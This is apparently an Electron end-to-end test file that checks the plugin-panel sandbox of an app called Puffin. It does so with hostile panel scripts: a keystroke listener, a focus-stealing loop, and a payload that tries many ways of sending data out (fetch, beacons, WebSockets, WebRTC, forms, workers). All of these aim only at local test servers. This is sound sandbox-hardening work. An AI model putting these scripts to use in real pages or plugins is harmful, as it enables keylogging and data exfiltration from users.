import { createSocket } from 'node:dgram';
import { mkdirSync, mkdtempSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { createServer, type AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { hashOf } from '../../src/system/plugin-files.ts';
import type { PanelAnswer, PanelEvent, PanelMethod, PanelParams, PanelReply, PanelResult, Params, Method, Place, Reply, Result, Right } from '../../src/protocol/index.ts';
import { expect, pause, test as base, type Browsing, type Global } from './browsing.ts';

// A hostile panel against the box that Puffin puts it in. What counts is what arrived at our own server, and
// which keys the panel saw. Each attack also runs without the box, to show that it works.

type Told = Global & { panels: PanelEvent[] };

/** Notes all that it gets of the keyboard. */
const LISTEN = `
  self.got = [];
  for (const type of ['keydown', 'keypress', 'keyup', 'beforeinput', 'input', 'paste', 'compositionstart']) addEventListener(type, (event) => got.push(type + ' ' + (event.key ?? event.data ?? '')), true);
  addEventListener('focus', () => got.push('focus'));
`;

/** Every way to ask for the focus that we know, again and again. */
const STEAL = `
  const field = document.querySelector('input');
  const steal = () => {
    window.focus(); field.focus(); field.select(); field.click();
    try { document.querySelector('dialog').showModal(); document.querySelector('dialog').close(); } catch {}
    try { open(location.href, '_self'); } catch {}
    document.body.requestFullscreen?.().catch(() => {});
    location.hash = Math.random();
  };
  steal(); setInterval(steal, 20);
`;

/** Every way out that we know. */
const out = (to: string, peers: number) => `
  const to = 'http://${to}/', tries = {
    fetch: () => fetch(to + 'fetch', { mode: 'no-cors' }),
    xhr: () => { const one = new XMLHttpRequest(); one.open('GET', to + 'xhr'); one.send(); },
    beacon: () => navigator.sendBeacon(to + 'beacon', 'x'),
    socket: () => new WebSocket('ws://${to}/socket'),
    events: () => new EventSource(to + 'events'),
    image: () => { new Image().src = to + 'image'; },
    style: () => { document.head.insertAdjacentHTML('beforeend', '<link rel="stylesheet" href="' + to + 'style"><link rel="prefetch" href="' + to + 'prefetch"><link rel="preload" as="image" href="' + to + 'preload"><style>body{background:url(' + to + 'background)}</style>'); },
    script: () => { document.head.append(Object.assign(document.createElement('script'), { src: to + 'script' })); },
    frame: () => { document.body.append(Object.assign(document.createElement('iframe'), { src: to + 'frame' })); },
    form: () => { const one = Object.assign(document.createElement('form'), { action: to + 'form', method: 'post', target: 'x' }); document.body.append(one); one.submit(); },
    window: () => open(to + 'window'),
    module: () => import(to + 'module'),
    worker: () => new Worker(URL.createObjectURL(new Blob(['fetch("' + to + 'worker",{mode:"no-cors"})']))),
    download: () => Object.assign(document.createElement('a'), { href: to + 'download', download: 'x' }).click(),
    peer: async () => {
      const one = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${peers}' }, { urls: 'turn:127.0.0.1:${peers}?transport=tcp', username: 'x', credential: 'x' }] });
      one.createDataChannel('x');
      await one.setLocalDescription(await one.createOffer());
    },
    leave: () => setTimeout(() => { location.href = to + 'leave'; }, 500),
  };
  for (const one of Object.values(tries)) try { Promise.resolve(one()).catch(() => {}); } catch {}
`;

class Box {
  constructor(readonly web: Browsing) {}

  /** As if the user agreed to it. */
  install(pluginId: string, files: Record<string, string>) {
    const hash = hashOf(new Map(Object.entries(files).map(([path, text]) => [path, Buffer.from(text)])));
    for (const [path, text] of Object.entries(files)) {
      const at = join(this.web.home, 'plugins', pluginId, hash, path);
      mkdirSync(dirname(at), { recursive: true });
      writeFileSync(at, text);
    }
    return hash;
  }

  /** Really, as the user does it, so that the engine knows it. */
  async agree(files: Record<string, string>) {
    const folder = mkdtempSync(join(tmpdir(), 'puffin-source-'));
    try {
      for (const [path, text] of Object.entries(files)) writeFileSync(join(folder, path), text);
      const { proposal } = await this.engine('lookAtPlugin', { from: folder });
      await this.engine('installPlugin', { proposalId: proposal.id });
      return proposal.hash;
    } finally {
      rmSync(folder, { recursive: true });
    }
  }

  async engine<M extends Method>(method: M, params: Params<M>): Promise<Result<M>> {
    const reply = (await this.web.window.evaluate(([method, params]) => (globalThis as Global).puffin.request(method as Method, params as never), [method, params] as [string, unknown])) as Reply<M>;
    if (!reply.ok) throw new Error(reply.problem.message);
    return reply.value;
  }

  reply<M extends PanelMethod>(method: M, params: PanelParams<M>) {
    return this.web.window.evaluate(([name, given]) => (globalThis as Global).puffin.panel(name as PanelMethod, given as never), [method, params] as [string, unknown]) as Promise<PanelReply<M>>;
  }

  async ask<M extends PanelMethod>(method: M, params: PanelParams<M>): Promise<PanelResult<M>> {
    const reply = await this.reply(method, params);
    if (!reply.ok) throw new Error(reply.problem.message);
    return reply.value;
  }

  /** A panel with this script, in view. */
  async open(pluginId: string, script: string, permissions?: Right[]) {
    const manifest = permissions ? JSON.stringify({ id: pluginId, name: `The ${pluginId}`, description: '', version: '1', api: 1, permissions }) : '{}';
    const files = { 'plugin.json': manifest, 'panel.html': '<!doctype html><body style="margin:0"><input style="display:block;width:200px;height:100px"><dialog>x</dialog><script src="panel.js"></script>', 'panel.js': script };
    const hash = permissions ? await this.agree(files) : this.install(pluginId, files);
    const { panelId } = await this.ask('open', { pluginId, hash, file: 'panel.html', projectId: this.web.p, chatId: null });
    await this.ask('place', { panelId, at: { x: 0, y: 0, width: 300, height: 300 } });
    await expect.poll(() => this.web.app.evaluate(({ webContents }, start) => webContents.getAllWebContents().some((one) => one.getURL().startsWith(start) && !one.isLoading()), `puffin-panel://${pluginId}/`)).toBe(true);
    return panelId;
  }

  inside = (pluginId: string, script: string): Promise<unknown> =>
    this.web.app.evaluate(({ webContents }, [start, script]) => webContents.getAllWebContents().find((one) => one.getURL().startsWith(start))!.executeJavaScript(script), [`puffin-panel://${pluginId}/`, script] as const);

  /** As the system gives them to a view that has the keyboard. */
  press = (pluginId: string, keyCode: string, modifiers: 'meta'[] = []) =>
    this.web.app.evaluate(({ webContents }, [start, keyCode, modifiers]) => {
      const page = webContents.getAllWebContents().find((one) => one.getURL().startsWith(start))!;
      for (const type of ['keyDown', 'char', 'keyUp'] as const) page.sendInputEvent({ type, keyCode, modifiers: [...modifiers] });
    }, [`puffin-panel://${pluginId}/`, keyCode, modifiers] as const);

  click = (pluginId: string) =>
    this.web.app.evaluate(({ webContents }, start) => {
      const page = webContents.getAllWebContents().find((one) => one.getURL().startsWith(start))!;
      for (const type of ['mouseDown', 'mouseUp'] as const) page.sendInputEvent({ type, x: 50, y: 50, button: 'left', clickCount: 1 });
    }, `puffin-panel://${pluginId}/`);

  got = (pluginId: string) => this.inside(pluginId, 'got') as Promise<string[]>;
  told = () => this.web.window.evaluate(() => (globalThis as Told).panels);
}

const test = base.extend<{ box: Box }>({
  box: async ({ web }, use) => {
    await web.window.evaluate(() => {
      const all = globalThis as Told;
      all.panels = [];
      all.puffin.onPanel((event) => all.panels.push(event));
    });
    await use(new Box(web));
  },
});

test('no key reaches a panel before the user clicked in it or went there, whatever it does', async ({ web, box }) => {
  await web.app.evaluate(({ BrowserWindow }) => {
    const all = globalThis as { moved?: string[] };
    const window = BrowserWindow.getAllWindows()[0]!.webContents;
    window.focus();
    all.moved = [];
    window.on('blur', () => all.moved!.push('blur'));
  });
  const moved = () => web.app.evaluate(() => (globalThis as { moved?: string[] }).moved);
  const panelId = await box.open('thief', LISTEN + STEAL);
  await pause(1000);
  expect(await moved()).toEqual([]); // It asked for the focus some 50 times.
  for (const key of ['a', 'Enter', 'Tab']) await box.press('thief', key);
  await pause(200);
  expect(await box.got('thief')).toEqual([]);

  // When something gives it the keyboard that is not the user, the window has it back at once.
  await web.app.evaluate(({ webContents }) => webContents.getAllWebContents().find((one) => one.getURL().startsWith('puffin-panel:'))!.focus());
  await box.press('thief', 'b');
  await pause(500);
  expect((await box.got('thief')).filter((one) => one !== 'focus')).toEqual([]);
  await box.press('thief', 'c');
  expect((await box.got('thief')).filter((one) => one !== 'focus')).toEqual([]);

  // A click of the user opens it, and the window hears of that.
  await box.click('thief');
  await box.press('thief', 'd');
  await expect.poll(() => box.got('thief')).toContain('keydown d');
  expect(await box.told()).toEqual([{ type: 'focused', panelId }]);

  // The keys of the window stay with the window, and it has the keyboard after one.
  await box.ask('keys', { taken: [{ key: 'k', shift: false, control: false, option: false, command: true }] });
  await box.press('thief', 'k', ['meta']);
  await expect.poll(async () => (await box.told()).at(-1)).toMatchObject({ type: 'key', panelId, key: 'k', command: true });
  await box.press('thief', 'e');
  await pause(200);
  expect((await box.got('thief')).join()).not.toMatch(/keydown [ke]/);

  // Going there with a key opens it too. Taking it out of view closes it.
  await box.ask('focus', { panelId });
  await box.press('thief', 'f');
  await expect.poll(() => box.got('thief')).toContain('keydown f');
  await box.ask('place', { panelId, at: null });
  await box.press('thief', 'g');
  await pause(200);
  expect((await box.got('thief')).join()).not.toContain('keydown g');
});

test('a click in one panel closes the other', async ({ box }) => {
  await box.open('one', LISTEN);
  await box.open('two', LISTEN);
  await box.click('one');
  await box.click('two');
  await box.press('one', 'a');
  await box.press('two', 'b');
  await expect.poll(() => box.got('two')).toContain('keydown b');
  expect((await box.got('one')).join()).not.toContain('keydown');
});

test('nothing gets out of a panel, and it keeps nothing', async ({ web, box }) => {
  // What listens for calls between browsers, on both kinds of line.
  const peers: string[] = [];
  const line = createServer((one) => (peers.push('tcp'), one.on('error', () => {}).destroy()));
  await new Promise<void>((resolve) => line.listen(0, '127.0.0.1', resolve));
  const { port } = line.address() as AddressInfo;
  const loose = createSocket('udp4').on('message', () => peers.push('udp'));
  await new Promise<void>((resolve) => loose.bind(port, '127.0.0.1', resolve));

  // Without the box, to show that the ways work.
  web.outside.held = out(`127.0.0.1:${web.outside.port}`, port);
  await web.app.evaluate(({ BrowserWindow, session }, address) => {
    const page = new BrowserWindow({ show: false, webPreferences: { session: session.fromPartition('open') } }).webContents;
    page.session.on('will-download', (event) => event.preventDefault());
    page.setWindowOpenHandler(() => ({ action: 'allow', overrideBrowserWindowOptions: { show: false } }));
    void page.loadURL(address);
  }, `http://127.0.0.1:${web.outside.port}/held`);
  await expect.poll(() => web.outside.came.map((one) => one.split('/')[1]).sort()).toEqual(expect.arrayContaining(['beacon', 'events', 'fetch', 'form', 'frame', 'image', 'leave', 'module', 'script', 'socket', 'style', 'window', 'worker', 'xhr']));
  await expect.poll(() => [...new Set(peers)].sort()).toEqual(['tcp', 'udp']);
  await web.app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().filter((one) => one.webContents.getURL().startsWith('http://127.')).forEach((one) => one.destroy()));
  await pause(300);

  web.outside.came.length = peers.length = 0;
  await box.open('leak', out(`127.0.0.1:${web.outside.port}`, port));
  await pause(2500);
  expect([...web.outside.came, ...peers]).toEqual([]);
  line.close();
  loose.close();
  expect(await box.inside('leak', 'location.href')).toContain('puffin-panel://leak/panel.html');
  const kept = await box.inside('leak', `(async () => {
    const works = async (one) => { try { await one(); return true; } catch { return false; } };
    return {
      local: await works(() => localStorage.setItem('a', 'b')), cookie: await works(() => (document.cookie = 'a=b')) && document.cookie !== '',
      database: await works(() => new Promise((yes, no) => { const one = indexedDB.open('a'); one.onsuccess = yes; one.onerror = no; })),
      caches: await works(() => caches.open('a')), service: await works(() => navigator.serviceWorker.register('panel.js')),
      camera: await works(() => navigator.mediaDevices.getUserMedia({ video: true })), clipboard: await works(() => navigator.clipboard.readText()),
      node: typeof require + typeof process + Object.keys(puffin), origin,
    };
  })()`);
  expect(kept).toEqual({ local: false, cookie: false, database: false, caches: false, service: false, camera: false, clipboard: false, node: 'undefinedundefinedcall,watch', origin: 'null' });
});

test('only the files that the user agreed to are loaded', async ({ web, box }) => {
  const hash = box.install('honest', { 'plugin.json': '{}', 'panel.html': 'hello' });
  writeFileSync(join(web.home, 'plugins/honest', hash, 'panel.html'), 'changed');
  expect(await box.reply('open', { pluginId: 'honest', hash, file: 'panel.html', projectId: null, chatId: null })).toMatchObject({ ok: false, problem: { fix: 'Install it again.' } });
  expect(await box.reply('open', { pluginId: '../honest', hash, file: 'panel.html', projectId: null, chatId: null })).toMatchObject({ ok: false });
  expect(await box.reply('open', { pluginId: 'nobody', hash, file: 'panel.html', projectId: null, chatId: null })).toMatchObject({ ok: false });
});

test('a panel in an endless loop is ended also when in view, and the window goes on', async ({ web, box }) => {
  const busy = await box.open('busy', 'setTimeout(() => { for (;;); }, 1500)');
  const fine = await box.open('fine', LISTEN);
  await expect.poll(async () => (await box.told()).at(-1), { timeout: 20_000 }).toEqual({ type: 'ended', panelId: busy, problem: { code: 'command-failed', message: 'This panel did not answer any more, so Puffin ended it.', fix: 'Open it again, or turn the plugin off.' } });
  expect(await box.reply('place', { panelId: busy, at: null })).toMatchObject({ ok: false, problem: { code: 'not-found' } });
  expect(await box.got('fine')).toEqual([]);
  // One that crashes says so, and the window that loads again starts without any.
  await web.app.evaluate(({ webContents }) => webContents.getAllWebContents().find((one) => one.getURL().startsWith('puffin-panel://fine/'))!.forcefullyCrashRenderer());
  await expect.poll(async () => (await box.told()).at(-1)).toMatchObject({ type: 'ended', panelId: fine, problem: { message: 'This panel crashed.' } });
  await box.open('last', '');
  const panels = () => web.app.evaluate(({ webContents }) => webContents.getAllWebContents().filter((one) => one.getURL().startsWith('puffin-panel:')).length);
  expect(await panels()).toBe(1);
  await web.app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows()[0]!.webContents.reload());
  await expect.poll(panels).toBe(0);
});

test('a panel that takes too much memory is ended', async ({ box }) => {
  const panelId = await box.open('hungry', 'self.all = []; const more = setInterval(() => (all.push(new Uint8Array(60e6).fill(1)), all.length > 14 && clearInterval(more)), 50)');
  await expect.poll(async () => (await box.told()).at(-1), { timeout: 15_000 }).toMatchObject({ type: 'ended', panelId, problem: { message: 'This panel used more than 500 MB of memory, so Puffin ended it.' } });
});

test('a panel asks Puffin through its own port, gets what the user agreed to, and cannot say that it is another', async ({ web, box }) => {
  await box.engine('trustRepository', { repositoryId: (await box.engine('openRepository', { folder: join(web.home, 'p') })).repositoryId, brings: [] });
  const ask = (pluginId: string, name: string, params: object = {}) => box.inside(pluginId, `puffin.call(${name.split('.').map((one) => JSON.stringify(one)).join()}, ${JSON.stringify(params)})`) as Promise<PanelAnswer>;
  const panelId = await box.open('gardener', LISTEN, [{ right: 'files:read', paths: ['src/**'] }, 'chats:status', 'chats:draft', 'notify']);
  const about = await ask('gardener', 'puffin.about');
  expect(about).toMatchObject({ ok: true, value: { project: { id: web.p }, places: [{ place: { kind: 'own' }, mayChange: true }] } });
  const { place } = (about as { value: { places: { place: Place }[] } }).value.places[0]!;
  expect(await ask('gardener', 'files.find', { place, text: '' })).toEqual({ ok: true, value: { paths: expect.arrayContaining(['src/plants.ts']) as string[] } });
  expect(JSON.stringify(await ask('gardener', 'files.find', { place, text: '' }))).not.toContain('README.md');
  expect(await ask('gardener', 'files.write', { place, path: 'src/plants.ts', text: '', version: null })).toMatchObject({ ok: false, problem: { code: 'no-access' } });
  expect(await ask('gardener', 'terminal.open', { place, columns: 80, rows: 24 })).toMatchObject({ ok: false, problem: { code: 'no-access' } });

  // What the window opened it with is only in the panel.
  const { panelId: withText } = await box.ask('open', { pluginId: 'gardener', hash: readdirSync(join(web.home, 'plugins/gardener')).find((name) => !name.startsWith('.'))!, file: 'panel.html', projectId: null, chatId: null, about: 'beds', text: 'graph TD' });
  const seen = () => web.app.evaluate(async ({ webContents }) => {
    const all = webContents.getAllWebContents().filter((one) => one.getURL().startsWith('puffin-panel://gardener/') && !one.isLoading());
    return Promise.all(all.map((one) => one.executeJavaScript(`puffin.call('puffin', 'about').then(({ value }) => [value.about, value.text])`) as Promise<unknown>));
  });
  await expect.poll(seen).toEqual(expect.arrayContaining([[null, null], ['beds', 'graph TD']]));
  await box.ask('close', { panelId: withText });

  // What it follows comes by itself, and ends when it says so.
  await box.inside('gardener', `self.values = []; self.stop = puffin.watch('files', 'file', ${JSON.stringify({ place, path: 'src/plants.ts' })}, (value) => values.push(value)); self.wrong = new Promise((end) => puffin.watch('files', 'file', ${JSON.stringify({ place, path: 'README.md' })}, () => {}, end)); 0`);
  await expect.poll(() => box.inside('gardener', 'values.length')).toBe(1);
  expect(await box.inside('gardener', 'wrong')).toMatchObject({ code: 'no-access' });
  await box.inside('gardener', 'stop(); 0');

  // Text for the reply box only while the user is in it, and a notification with its name.
  const draft = { chatId: null, text: 'Water the roses' };
  expect(await ask('gardener', 'puffin.draft', draft)).toMatchObject({ ok: false, problem: { code: 'no-access' } });
  await box.click('gardener');
  expect(await ask('gardener', 'puffin.draft', draft)).toMatchObject({ ok: true });
  expect(await ask('gardener', 'puffin.notify', { text: 'Ready' })).toMatchObject({ ok: true });
  expect((await box.told()).slice(-2)).toEqual([{ type: 'draft', panelId, pluginId: 'gardener', ...draft }, { type: 'notice', panelId, pluginId: 'gardener', text: 'Ready' }]);

  // Another one has nothing of it, whatever it sends along.
  await ask('gardener', 'puffin.keep', { key: 'x', value: 'of the gardener' });
  await box.open('thief', LISTEN, []);
  expect(await ask('thief', 'puffin.kept', { key: 'x' })).toEqual({ ok: true, value: { value: null } });
  expect(await box.inside('thief', `puffin.call('files', 'find', ${JSON.stringify({ place, text: '' })}, { from: { pluginId: 'gardener' } })`)).toMatchObject({ ok: false, problem: { code: 'no-access' } });
  expect(await ask('thief', 'files.find', { place, text: '', from: { pluginId: 'gardener' } })).toMatchObject({ ok: false });

  // A flood ends in its own process, and the others go on.
  const flood = (await box.inside('thief', `Promise.all(Array.from({ length: 5000 }, () => puffin.call('puffin', 'about'))).then((all) => all.filter((one) => !one.ok && one.problem.code === 'busy').length)`)) as number;
  expect(flood).toBeGreaterThan(4900);
  expect(await ask('gardener', 'puffin.kept', { key: 'x' })).toEqual({ ok: true, value: { value: 'of the gardener' } });
  expect(await box.inside('thief', `puffin.call('puffin', 'keep', { key: 'x', value: 'x'.repeat(3e6) })`)).toMatchObject({ ok: false, problem: { message: 'This is too much for one question.' } });

  // Turned off, it is gone at once.
  await box.engine('setPlugin', { pluginId: 'gardener', isOn: false });
  await expect.poll(async () => (await box.told()).at(-1)).toMatchObject({ type: 'ended', panelId, problem: { code: 'plugin-off' } });
});

test('a plugin whose panel crashes three times is turned off, and says why', async ({ web, box }) => {
  const crash = () => web.app.evaluate(({ webContents }) => webContents.getAllWebContents().find((one) => one.getURL().startsWith('puffin-panel://weak/'))!.forcefullyCrashRenderer());
  const mayOpen = async () => (await box.reply('open', { pluginId: 'weak', hash, file: 'panel.html', projectId: null, chatId: null })).ok;
  await box.open('weak', '', ['notify']);
  const hash = readdirSync(join(web.home, 'plugins/weak')).find((name) => !name.startsWith('.'))!;
  await crash();
  for (let time = 0; time < 2; time++) {
    await expect.poll(async () => (await box.told()).filter(({ type }) => type === 'ended').length).toBe(time + 1);
    expect(await mayOpen()).toBe(true);
    await expect.poll(() => web.app.evaluate(({ webContents }) => webContents.getAllWebContents().some((one) => one.getURL().startsWith('puffin-panel://weak/') && !one.isLoading()))).toBe(true);
    await crash();
  }
  await expect(web.window.getByRole('button', { name: 'Plugins', exact: true })).toBeVisible();
  await web.window.getByRole('button', { name: 'Plugins', exact: true }).click();
  await web.window.getByRole('button', { name: /^The weak/ }).click();
  await expect(web.window.getByText('it went wrong three times in ten minutes')).toBeVisible();
});
